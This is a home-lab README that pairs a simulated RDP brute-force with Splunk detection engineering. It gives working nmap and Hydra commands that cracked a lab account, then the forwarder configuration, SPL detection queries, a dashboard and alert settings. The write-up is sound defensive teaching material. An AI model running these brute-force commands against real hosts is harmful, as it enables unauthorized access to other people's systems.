# 🛡️ RDP Brute-Force Simulation & Detection with Splunk

> A hands-on **Red Team vs. Blue Team** home-lab project. I brute-forced Windows RDP with **Hydra** (Red Team), forwarded Windows Security logs to **Splunk** via the **Universal Forwarder**, and built a **detection query, dashboard, and real-time alert** to catch the attack (Blue Team).

![Platform](https://img.shields.io/badge/Platform-Windows%20%7C%20Kali%20Linux-blue)
![SIEM](https://img.shields.io/badge/SIEM-Splunk-orange)
![Attack](https://img.shields.io/badge/Attack-RDP%20Brute--Force-red)
![Detection](https://img.shields.io/badge/Detection-Event%20ID%204625-green)
![Environment](https://img.shields.io/badge/Environment-Isolated%20Lab-yellow)

---

## 📌 Table of Contents

1. [Summary](#-summary)
2. [Objective](#-objective)
3. [Lab Architecture & Setup](#-lab-architecture--setup)
4. [Tools Used](#-tools-used)
5. [Step 1 — Performing the Attack (Red Team)](#-step-1--performing-the-attack-red-team)
6. [Step 2 — Forwarding Logs to Splunk (Blue Team Pipeline)](#-step-2--forwarding-logs-to-splunk-blue-team-pipeline)
7. [Step 3 — Detection Search Query (SPL)](#-step-3--detection-search-query-spl)
8. [Step 4 — Dashboard](#-step-4--dashboard)
9. [Step 5 — Real-Time Alert Configuration](#-step-5--real-time-alert-configuration)
10. [Screenshots / Evidence](#-screenshots--evidence)
11. [Results & Findings](#-results--findings)
12. [Lessons Learned & Improvements](#-lessons-learned--improvements)
13. [Disclaimer](#-disclaimer)

---

## 📝 Summary

This project simulates a real-world **RDP (Remote Desktop Protocol) brute-force attack** and demonstrates how a **Security Operations Center (SOC)** would detect it using a SIEM.

Acting as the **Red Team**, I enumerated an exposed Windows host, discovered an open RDP service on port `3389`, and used **Hydra** with the `rockyou.txt` wordlist to brute-force valid credentials. Acting as the **Blue Team**, I shipped the Windows **Security Event Logs** to **Splunk** using the **Splunk Universal Forwarder**, then engineered a detection based on **Windows Event ID 4625 (failed logon)**, visualized the attack in a **dashboard**, and configured a **real-time alert** that fires when a brute-force pattern is observed.

The result: **107 failed logon attempts** from a single source IP followed by **1 successful logon** — a textbook brute-force compromise, detected end-to-end.

---

## 🎯 Objective

The goal of this project was to build and demonstrate a **complete detection engineering workflow** — from attacker action to analyst alert — inside a controlled lab.

**SOC skills demonstrated:**

- **Log source onboarding** — deploying and configuring the Splunk Universal Forwarder to collect Windows Security logs.
- **Detection engineering** — translating attacker behavior (repeated failed logons) into a reliable SPL detection.
- **Threat correlation** — distinguishing a *failed* brute-force from a *successful* compromise by correlating Event ID 4625 with 4624.
- **SIEM dashboarding & alerting** — building visualizations and a real-time alert that a SOC analyst would triage.
- **Adversary emulation** — understanding the attacker's toolset (Hydra, nmap) to write better detections.
- **Incident analysis** — reading the telemetry to reconstruct *what happened, from where, and against which account.*

This mirrors the core daily loop of a **Tier 1 / Tier 2 SOC Analyst** and a **Detection Engineer**: *ingest → detect → visualize → alert → investigate.*

---

## 🏗️ Lab Architecture & Setup

The lab is a fully **isolated virtual network** (`10.0.0.0/24`) with three hosts. No traffic touched any production or public network.

```
                        ISOLATED LAB NETWORK — 10.0.0.0/24
 ┌──────────────────────────────────────────────────────────────────────────┐
 │                                                                            │
 │   ┌────────────────────────┐         RDP brute-force        ┌──────────┐   │
 │   │   ATTACKER (Red Team)  │        (TCP 3389, Hydra)       │  TARGET  │   │
 │   │   Kali Linux 2025.2    │  ───────────────────────────▶  │ Windows  │   │
 │   │   IP: 10.0.0.21        │                                │10.0.0.27 │   │
 │   └────────────────────────┘                                └────┬─────┘   │
 │                                                                   │         │
 │                                        Windows Security Event Logs│         │
 │                                        (forwarded on TCP 9997)    │         │
 │                                                                   ▼         │
 │                                                        ┌────────────────┐   │
 │                                                        │  SPLUNK SERVER │   │
 │                                                        │  (Indexer +    │   │
 │                                                        │  Search Head)  │   │
 │                                                        │  Blue Team SIEM│   │
 │                                                        └────────────────┘   │
 │                                                                            │
 └──────────────────────────────────────────────────────────────────────────┘
```

| Role | Host | IP Address | Purpose |
|------|------|-----------|---------|
| 🔴 **Attacker** | Kali Linux 2025.2 | `10.0.0.21` | Runs nmap + Hydra to enumerate and brute-force RDP |
| 🎯 **Target** | Windows (RDP enabled) | `10.0.0.27` | Victim host; generates Security event logs; runs the Universal Forwarder |
| 🔵 **SIEM** | Splunk Enterprise | `10.0.0.x` | Receives, indexes, and analyzes forwarded logs; hosts dashboard + alert |

**Data flow:** `Windows Security Event Log` → `Splunk Universal Forwarder (on the Windows host)` → `Splunk Indexer (TCP 9997)` → `Search / Dashboard / Alert`.

---

## 🧰 Tools Used

| Tool | Side | Role in the project |
|------|------|---------------------|
| **Nmap 7.99** | 🔴 Red | Port/service discovery on the target to confirm RDP (3389) is exposed |
| **Hydra 9.7** | 🔴 Red | Network brute-force of the RDP login using a wordlist |
| **rockyou.txt** | 🔴 Red | Password wordlist (bundled with Kali under `/usr/share/wordlists/`) |
| **Windows Event Viewer** | 🔵 Blue | Native Windows logging of authentication events (4625 / 4624) |
| **Splunk Universal Forwarder** | 🔵 Blue | Lightweight agent that ships Windows Security logs to Splunk |
| **Splunk Enterprise** | 🔵 Blue | SIEM — indexing, SPL search, dashboards, and alerting |

---

## 🔴 Step 1 — Performing the Attack (Red Team)

### 1a. Reconnaissance — Nmap service scan

First, I scanned all TCP ports on the target to identify exposed services and confirm RDP was reachable.

```bash
nmap -sV -p- 10.0.0.27
```

| Flag | Meaning |
|------|---------|
| `-sV` | Probe open ports to determine **service/version** info |
| `-p-` | Scan **all 65,535** TCP ports |

**Result — key open ports on `10.0.0.27`:**

```
PORT      STATE  SERVICE        VERSION
135/tcp   open   msrpc          Microsoft Windows RPC
139/tcp   open   netbios-ssn    Microsoft Windows netbios-ssn
445/tcp   open   microsoft-ds?
3389/tcp  open   ms-wbt-server  Microsoft Terminal Services   ← RDP (attack surface)
5040/tcp  open   unknown
```

Port **`3389/tcp` (ms-wbt-server)** confirmed RDP was open and became the target of the brute-force.

### 1b. Brute-force — Hydra against RDP

Using Hydra, I ran a dictionary attack against the RDP service for the user `labuser`.

```bash
hydra -l labuser -P /usr/share/wordlists/rockyou.txt rdp://10.0.0.27 -t 1 -V
```

| Flag | Meaning |
|------|---------|
| `-l labuser` | Single **login** name to test |
| `-P /usr/share/wordlists/rockyou.txt` | **Password list** to iterate through |
| `rdp://10.0.0.27` | Target **protocol + host** (RDP on the default port 3389) |
| `-t 1` | **1 parallel task** (RDP is unstable with high concurrency) |
| `-V` | **Verbose** — print every login/password attempt |

**Result — credentials cracked:**

```
[3389][rdp] host: 10.0.0.27   login: labuser   password: Pa$$w0rd
1 of 1 target successfully completed, 1 valid password found
```

> Every failed attempt above generated a **Windows Event ID 4625** on the target, and the final success generated a **4624** — exactly the telemetry the Blue Team detection relies on.

---

## 🔵 Step 2 — Forwarding Logs to Splunk (Blue Team Pipeline)

The Windows target runs the **Splunk Universal Forwarder (UF)**, a lightweight agent that reads the Windows Event Log and streams it to the Splunk indexer.

### 2a. What we monitor — Windows Security Event IDs

| Event ID | Meaning | Why it matters |
|----------|---------|----------------|
| **4625** | **An account failed to log on** | The core brute-force signal — many 4625s = password guessing |
| **4624** | **An account successfully logged on** | Correlated with 4625 to detect a *successful* compromise |

> RDP logons appear with **Logon Type 10 (RemoteInteractive)**; network logons appear as **Type 3**. Both carry the attacker's `Source_Network_Address`.

### 2b. `inputs.conf` — tell the forwarder which logs to collect

`inputs.conf` on the Windows host defines the WinEventLog inputs. It lives in the app/local directory of the forwarder, e.g.:
`C:\Program Files\SplunkUniversalForwarder\etc\apps\Splunk_TA_windows\local\inputs.conf`

```ini
[WinEventLog://Security]
disabled = 0
index = main
# Optional: only collect the auth events we care about to reduce noise
whitelist = 4624,4625,4634,4647,4648
renderXml = false

[WinEventLog://System]
disabled = 0
index = main

[WinEventLog://Application]
disabled = 0
index = main
```

### 2c. `outputs.conf` — tell the forwarder where to send the logs

`outputs.conf` points the forwarder at the Splunk indexer's receiving port (`9997`):
`C:\Program Files\SplunkUniversalForwarder\etc\system\local\outputs.conf`

```ini
[tcpout]
defaultGroup = primary_indexers

[tcpout:primary_indexers]
server = 10.0.0.x:9997

[tcpout-server://10.0.0.x:9997]
```

### 2d. Enable receiving on the Splunk server

On the Splunk indexer, enable the receiving port so the forwarder can connect:

```bash
# From the Splunk server CLI
./splunk enable listen 9997

# Then restart the forwarder on the Windows host so it picks up the config
"C:\Program Files\SplunkUniversalForwarder\bin\splunk.exe" restart
```

Once configured, Windows Security events flow into the `main` index and are searchable as `source="WinEventLog:Security"`.

---

## 🔍 Step 3 — Detection Search Query (SPL)

### Detection 1 — Brute-force pattern (many failed logons per source)

This search groups **failed logons (4625)** by account and source IP and flags any source with **more than 5 failures** — the hallmark of a brute-force.

```spl
index=main source="WinEventLog:Security" EventCode=4625
| stats count by Account_Name, Source_Network_Address
| where count > 5
```

**How it works:**
- `EventCode=4625` — isolate **failed logon** events only.
- `stats count by Account_Name, Source_Network_Address` — count failures per targeted account **and** attacking IP.
- `where count > 5` — surface only sources exceeding the brute-force threshold, suppressing normal mistyped-password noise.

### Detection 2 — Successful compromise after brute-force (4625 → 4624 correlation)

A high-fidelity detection: a source that produced **many failures AND at least one success** almost certainly cracked the password. This is the alert a SOC cares about most.

```spl
index=main source="WinEventLog:Security" (EventCode=4625 OR EventCode=4624)
| stats count(eval(EventCode=4625)) as Failed count(eval(EventCode=4624)) as Success by Source_Network_Address
| where Failed > 5 AND Success > 0
```

**How it works:**
- Pull both **failed (4625)** and **successful (4624)** logons.
- Use `count(eval(...))` to tally `Failed` and `Success` **separately** per source IP.
- `where Failed > 5 AND Success > 0` — flag any IP that hammered the host **and then got in** → likely successful brute-force.

> In this lab, source `10.0.0.21` returned **Failed = 107, Success = 1** — a confirmed compromise.

---

## 📊 Step 4 — Dashboard

I built a **"RDP Brute-Force Monitoring"** dashboard in Splunk to give an analyst an at-a-glance view of authentication activity. Panels include:

| Panel | Visualization | Backing search (summary) |
|-------|---------------|--------------------------|
| **Failed Logons Over Time** | Line / column timechart | `EventCode=4625 \| timechart span=1m count` — spot the burst |
| **Top Source IPs by Failed Logons** | Bar chart | `EventCode=4625 \| stats count by Source_Network_Address \| sort -count` |
| **Targeted Accounts** | Bar chart / table | `EventCode=4625 \| stats count by Account_Name` |
| **Failed vs. Successful Logons** | Single-value / column | Correlation of 4625 vs 4624 per source |
| **Brute-Force Alerts (count > 5)** | Statistics table | Detection 1 SPL as a live table |
| **Compromise Watch (Failed >5 & Success >0)** | Statistics table + red single-value | Detection 2 SPL |

The dashboard uses a **relative time picker** (e.g., last 15/60 minutes) so the analyst can pivot between real-time monitoring and historical review.

---

## 🚨 Step 5 — Real-Time Alert Configuration

I saved Detection 1 as a **real-time alert** so the SOC is notified the moment a brute-force pattern emerges.

| Setting | Value |
|---------|-------|
| **Alert name** | `RDP Brute-Force Detected — Multiple Failed Logons` |
| **Search (SPL)** | `index=main source="WinEventLog:Security" EventCode=4625 \| stats count by Account_Name, Source_Network_Address \| where count > 5` |
| **Alert type** | Real-time (or scheduled every 1 minute) |
| **Time window** | Rolling **5 minutes** |
| **Trigger condition** | **Number of Results > 0** (i.e., any source with **> 5 failed logons in 5 minutes**) |
| **Trigger mode** | Once per search result / throttled per `Source_Network_Address` |
| **Throttle** | Suppress duplicate alerts for the same source for **10 minutes** |
| **Severity** | High |
| **Trigger actions** | Add to **Triggered Alerts**, send **email** to the SOC inbox, (optional) webhook to Slack/Teams |

**Plain-English trigger:** *"If any single source IP causes more than 5 failed Windows logons within a 5-minute window, raise a High-severity alert."*

Saved-search / `savedsearches.conf` equivalent:

```ini
[RDP Brute-Force Detected - Multiple Failed Logons]
search = index=main source="WinEventLog:Security" EventCode=4625 \
| stats count by Account_Name, Source_Network_Address | where count > 5
dispatch.earliest_time = -5m
dispatch.latest_time = now
cron_schedule = */1 * * * *
enableSched = 1
alert.track = 1
alert_type = number of events
alert_comparator = greater than
alert_threshold = 0
alert.severity = 5
action.email = 1
action.email.to = soc-team@lab.local
```

---

## 📸 Screenshots / Evidence

> **Where to add your screenshots:** all evidence images live in the [`images/`](images/) folder and are embedded below. To swap in your own, replace the files in `images/` (keep the same filenames) or update the paths.

### 1. Reconnaissance — Nmap confirms RDP (3389) is open
![Nmap scan of the target showing RDP open on port 3389](images/01_nmap_scan.png)

### 2. Attack — Hydra cracks the RDP password
![Hydra brute-forcing RDP and recovering labuser:Pa$$w0rd](images/02_hydra_rdp_bruteforce.png)

### 3. 🎯 Detection — Splunk flags failed RDP logons (Event ID 4625)
> **This is the key detection screenshot** — 107 failed logons from `10.0.0.21`.

![Splunk search showing failed logon count grouped by account and source IP](images/03_splunk_failed_logon_detection.png)

### 4. Correlation — Failed vs. successful logons (compromise confirmed)
![Splunk search correlating 4625 and 4624 showing Failed=107, Success=1](images/04_splunk_failed_vs_success.png)

---

## 📈 Results & Findings

- ✅ **Attack succeeded:** Hydra recovered valid RDP credentials — `labuser : Pa$$w0rd` — from the `rockyou.txt` wordlist against `10.0.0.27:3389`.
- ✅ **Detection succeeded:** Splunk surfaced **107 failed logon events (Event ID 4625)** originating from a single source, **`10.0.0.21`**, targeting the same host.
- ✅ **Compromise confirmed via correlation:** the 4625 → 4624 correlation search reported **Failed = 107, Success = 1** for source `10.0.0.21` — proving the brute-force didn't just make noise, it *worked*.
- ✅ **Alert fired:** the real-time alert triggered on the `count > 5` threshold, exactly as a production SOC alert would.

**Interpretation for an analyst:** A single external source made over one hundred failed authentication attempts against one account in a short window, immediately followed by a successful logon from the same IP. This is a **high-confidence indicator of a successful brute-force compromise** and would warrant immediate containment (disable the account, isolate the host, force a password reset, hunt for post-exploitation activity).

---

## 💡 Lessons Learned & Improvements

**What I learned:**
- How attacker behavior maps directly to **specific Windows Event IDs**, and why correlating 4625 with 4624 turns a noisy signal into a high-fidelity one.
- How to onboard a Windows log source end-to-end with the **Universal Forwarder** (`inputs.conf` / `outputs.conf` / receiving port).
- How to move from a raw search to a **reusable detection, dashboard, and alert** — the detection-engineering lifecycle.
- Why thresholds and **throttling** matter to keep alerts actionable and avoid analyst fatigue.

**What I'd improve next:**
- **Tune thresholds dynamically** — use `streamstats` / time-windowed rates instead of a static `count > 5`, and baseline per-account normal failure rates.
- **Enrich alerts** — add GeoIP, asset criticality, and account context; map the detection to **MITRE ATT&CK T1110 (Brute Force)** and **T1021.001 (Remote Services: RDP)**.
- **Harden the target** to break the attack: enforce an **account-lockout policy**, require **Network Level Authentication (NLA)**, enforce **strong/complex passwords + MFA**, and remove RDP from direct exposure (VPN / RD Gateway / jump host).
- **Reduce dwell time** — add an automated **SOAR** response (auto-disable the account or block the source IP at the firewall on trigger).
- **Expand coverage** — add detections for password spraying, NTLM/Kerberos anomalies, and impossible-travel logons.

---

## ⚠️ Disclaimer

> This project was performed entirely within an **isolated, controlled home-lab environment** that I own, on virtual machines connected to a private network with **no access to production systems, third-party infrastructure, or the public internet**. All IP addresses, accounts, and credentials belong to the lab.
>
> The content is provided **strictly for educational and defensive (Blue Team) research purposes** — to understand attacker techniques in order to build better detections. **Do not** use these tools or techniques against any system you do not own or lack **explicit written authorization** to test. Unauthorized access to computer systems is illegal. The author assumes no liability for misuse.

---

<p align="center"><i>Built as a hands-on SOC / detection-engineering portfolio project — Red Team attack, Blue Team detection, one pipeline.</i></p>
